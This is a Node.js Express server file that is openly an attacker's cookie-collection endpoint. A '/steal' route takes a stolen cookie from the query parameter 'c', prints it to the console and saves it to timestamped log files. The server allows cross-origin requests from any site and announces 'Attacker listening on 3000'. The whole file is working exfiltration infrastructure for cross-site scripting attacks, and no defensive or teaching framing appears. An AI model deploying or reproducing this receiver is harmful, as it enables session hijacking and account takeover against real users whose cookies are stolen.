const express = require("express");
const fs = require("node:fs");
const path = require("node:path");

const app = express();


const logsDir =
    path.join(__dirname, "logs");

if (!fs.existsSync(logsDir)) {

    fs.mkdirSync(logsDir);
}


app.use((req, res, next) => {

    res.setHeader(
        "Access-Control-Allow-Origin",
        "*"
    );

    next();
});


app.get("/steal", (req, res) => {

    console.log(
        "[COOKIE]",
        req.query.c
    );


    const fileName =
        new Date()
            .toISOString()
            .replace(/:/g, "-") +
        ".txt";


    const filePath =
        path.join(
            logsDir,
            fileName
        );

    

    fs.writeFileSync(
        filePath,
        `[COOKIE]: ${req.query.c}`
    );

    res.send("ok");
});
app.listen(3000, "0.0.0.0", () => {

    console.log(
        "Attacker listening on 3000"
    );
});